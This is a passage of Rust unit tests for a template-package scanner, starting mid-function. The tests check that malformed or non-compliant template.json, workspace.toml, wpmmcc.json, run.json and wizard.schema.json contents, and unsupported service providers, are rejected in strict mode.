        let ok_rep = scan_tplpkg_bytes_with_spec(&valid_pkg, Some("ai-llm"), true).unwrap();
        assert!(ok_rep.spec_compliant);
        assert!(ok_rep.has_wizard_schema);
        assert_eq!(ok_rep.detected_profile.as_deref(), Some("ai-llm"));
        assert!(ok_rep.missing_required_files.is_empty());

        // Mismatched expected profile fails strict_spec
        assert!(scan_tplpkg_bytes_with_spec(&valid_pkg, Some("web"), true).is_err());

        // Invalid template.json or missing profile string fails strict_spec
        let bad_json_pkg = build_tar_zst(vec![
            ("template.json", EntryType::Regular, b"{not-json", None),
            ("scaffold/wpmmcc.json", EntryType::Regular, b"{}", None),
            (
                "scaffold/workspace.toml",
                EntryType::Regular,
                b"schema_version = \"1.0\"\n",
                None,
            ),
            ("scaffold/AGENTS.md", EntryType::Regular, b"", None),
            ("scaffold/standards/constitution.md", EntryType::Regular, b"", None),
        ]);
        assert!(scan_tplpkg_bytes_with_spec(&bad_json_pkg, Some("web"), true).is_err());

        let no_profile_pkg = build_tar_zst(vec![
            ("template.json", EntryType::Regular, br#"{"name":"x"}"#, None),
            ("scaffold/wpmmcc.json", EntryType::Regular, b"{}", None),
            (
                "scaffold/workspace.toml",
                EntryType::Regular,
                b"schema_version = \"1.0\"\n",
                None,
            ),
            ("scaffold/AGENTS.md", EntryType::Regular, b"", None),
            ("scaffold/standards/constitution.md", EntryType::Regular, b"", None),
        ]);
        assert!(scan_tplpkg_bytes_with_spec(&no_profile_pkg, None, true).is_err());
    }

    #[test]
    fn il06_validates_workspace_toml_providers_and_recipe_schemas() {
        let make_pkg = |wpmmcc: &[u8], ws_toml: &[u8], run_json: Option<&[u8]>, wiz: Option<&[u8]>| {
            let mut entries = vec![
                (
                    "template.json",
                    EntryType::Regular,
                    br#"{"schema_version":"1.0","template_id":"t-il06","profile":"web"}"#.as_slice(),
                    None,
                ),
                ("scaffold/wpmmcc.json", EntryType::Regular, wpmmcc, None),
                ("scaffold/workspace.toml", EntryType::Regular, ws_toml, None),
                ("scaffold/AGENTS.md", EntryType::Regular, b"# AGENTS".as_slice(), None),
                (
                    "scaffold/standards/constitution.md",
                    EntryType::Regular,
                    b"# Rules".as_slice(),
                    None,
                ),
            ];
            if let Some(rj) = run_json {
                entries.push(("scaffold/run.json", EntryType::Regular, rj, None));
            }
            if let Some(w) = wiz {
                entries.push(("wizard.schema.json", EntryType::Regular, w, None));
            }
            build_tar_zst(entries)
        };

        // Reject unsupported providers (`pixi`, `conda`, `devcontainer`, `ddev`, `unknown`)
        for bad_prov in ["pixi", "conda", "devcontainer", "ddev", "unknown-provider"] {
            let ws = format!(
                "schema_version = \"1.0\"\n[[services]]\nid = \"svc\"\nprovider = \"{bad_prov}\"\n"
            );
            let pkg = make_pkg(b"{}", ws.as_bytes(), None, None);
            assert!(
                scan_tplpkg_bytes_with_spec(&pkg, Some("web"), true).is_err(),
                "provider `{bad_prov}` must be rejected in strict mode"
            );
            let rep = scan_tplpkg_bytes(&pkg).unwrap();
            assert!(!rep.spec_compliant, "provider `{bad_prov}` must set spec_compliant=false");
        }

        // Accept every allowed provider
        for good_prov in ALLOWED_WORKSPACE_PROVIDERS {
            let ws = format!(
                "schema_version = \"1.0\"\n[[services]]\nid = \"svc\"\nprovider = \"{good_prov}\"\n"
            );
            let pkg = make_pkg(b"{}", ws.as_bytes(), None, None);
            let rep = scan_tplpkg_bytes_with_spec(&pkg, Some("web"), true)
                .unwrap_or_else(|e| panic!("allowed provider `{good_prov}` should pass: {e}"));
            assert!(rep.spec_compliant);
        }

        // Invalid TOML syntax or missing/wrong schema_version in workspace.toml rejected
        let bad_toml = make_pkg(b"{}", b"schema_version = [unclosed", None, None);
        assert!(scan_tplpkg_bytes_with_spec(&bad_toml, Some("web"), true).is_err());

        let missing_sv = make_pkg(b"{}", b"[workspace]\nname = \"x\"\n", None, None);
        assert!(scan_tplpkg_bytes_with_spec(&missing_sv, Some("web"), true).is_err());

        let wrong_sv = make_pkg(b"{}", b"schema_version = \"2.0\"\n", None, None);
        assert!(scan_tplpkg_bytes_with_spec(&wrong_sv, Some("web"), true).is_err());

        // Invalid scaffold/wpmmcc.json (bad JSON, non-object, wrong schema_version)
        let bad_wpmmcc = make_pkg(b"{bad", b"schema_version = \"1.0\"\n", None, None);
        assert!(scan_tplpkg_bytes_with_spec(&bad_wpmmcc, Some("web"), true).is_err());
        let wrong_wpmmcc_sv = make_pkg(
            br#"{"schema_version":"2.0"}"#,
            b"schema_version = \"1.0\"\n",
            None,
            None,
        );
        assert!(scan_tplpkg_bytes_with_spec(&wrong_wpmmcc_sv, Some("web"), true).is_err());

        // Invalid scaffold/run.json (missing targets, non-array targets, wrong schema_version, bad JSON)
        let bad_run_no_targets = make_pkg(
            b"{}",
            b"schema_version = \"1.0\"\n",
            Some(br#"{"schema_version":"1.0"}"#),
            None,
        );
        assert!(scan_tplpkg_bytes_with_spec(&bad_run_no_targets, Some("web"), true).is_err());
        let bad_run_targets_type = make_pkg(
            b"{}",
            b"schema_version = \"1.0\"\n",
            Some(br#"{"targets":"not-an-array"}"#),
            None,
        );
        assert!(scan_tplpkg_bytes_with_spec(&bad_run_targets_type, Some("web"), true).is_err());
        let bad_run_sv = make_pkg(
            b"{}",
            b"schema_version = \"1.0\"\n",
            Some(br#"{"schema_version":"2.0","targets":[]}"#),
            None,
        );
        assert!(scan_tplpkg_bytes_with_spec(&bad_run_sv, Some("web"), true).is_err());

        // Invalid wizard.schema.json (bad JSON or non-object)
        let bad_wiz_json = make_pkg(b"{}", b"schema_version = \"1.0\"\n", None, Some(b"{broken"));
        assert!(scan_tplpkg_bytes_with_spec(&bad_wiz_json, Some("web"), true).is_err());
        let bad_wiz_array = make_pkg(b"{}", b"schema_version = \"1.0\"\n", None, Some(b"[]"));
        assert!(scan_tplpkg_bytes_with_spec(&bad_wiz_array, Some("web"), true).is_err());

        // R-09 Cloud Parity: Accept supported scalar/select field types across Format A/B/C
        let ok_wiz_props = make_pkg(
            b"{}",
            b"schema_version = \"1.0\"\n",
            None,
            Some(
                br#"{
                    "type": "object",
                    "properties": {
                        "name": { "type": "string", "default": "demo" },
                        "port": { "type": "integer", "default": 8080 },
                        "ratio": { "type": "number", "default": 0.5 },
                        "enabled": { "type": "boolean", "default": true },
                        "env": { "type": "select", "enum": ["dev", "prod"], "default": "dev" }
                    }
                }"#,
            ),
        );
        let ok_rep = scan_tplpkg_bytes_with_spec(&ok_wiz_props, Some("web"), true).unwrap();
        assert!(ok_rep.spec_compliant);

        // R-09 Cloud Parity: Reject unsupported field types (`array`, `object`, unknown, empty, non-string)
        for bad_wiz in [
            br#"{"type":"object","properties":{"tags":{"type":"array","default":["a","b"]}}}"#.as_slice(),
            br#"{"type":"object","properties":{"nested":{"type":"object"}}}"#.as_slice(),
            br#"{"type":"object","properties":{"weird":{"type":"datetime"}}}"#.as_slice(),
            br#"{"type":"object","properties":{"multi":{"type":["string","null"]}}}"#.as_slice(),
            br#"{"fields":[{"key":"tags","type":"array"}]}"#.as_slice(),
            br#"{"fields":[{"key":"cfg","field_type":"object"}]}"#.as_slice(),
            br#"{"steps":[{"title":"S1","fields":[{"key":"x","type":"unknown"}]}]}"#.as_slice(),
            br#"{"properties":{"arr_def":{"type":"string","default":["a"]}}}"#.as_slice(),
        ] {
            let pkg = make_pkg(b"{}", b"schema_version = \"1.0\"\n", None, Some(bad_wiz));
            assert!(
                scan_tplpkg_bytes_with_spec(&pkg, Some("web"), true).is_err(),
                "unsupported wizard schema must be rejected in strict mode: {}",
                String::from_utf8_lossy(bad_wiz)
            );
            let non_strict = scan_tplpkg_bytes(&pkg).unwrap();
            assert!(
                !non_strict.spec_compliant,
                "unsupported wizard schema must set spec_compliant=false: {}",
                String::from_utf8_lossy(bad_wiz)
            );
        }
    }
}
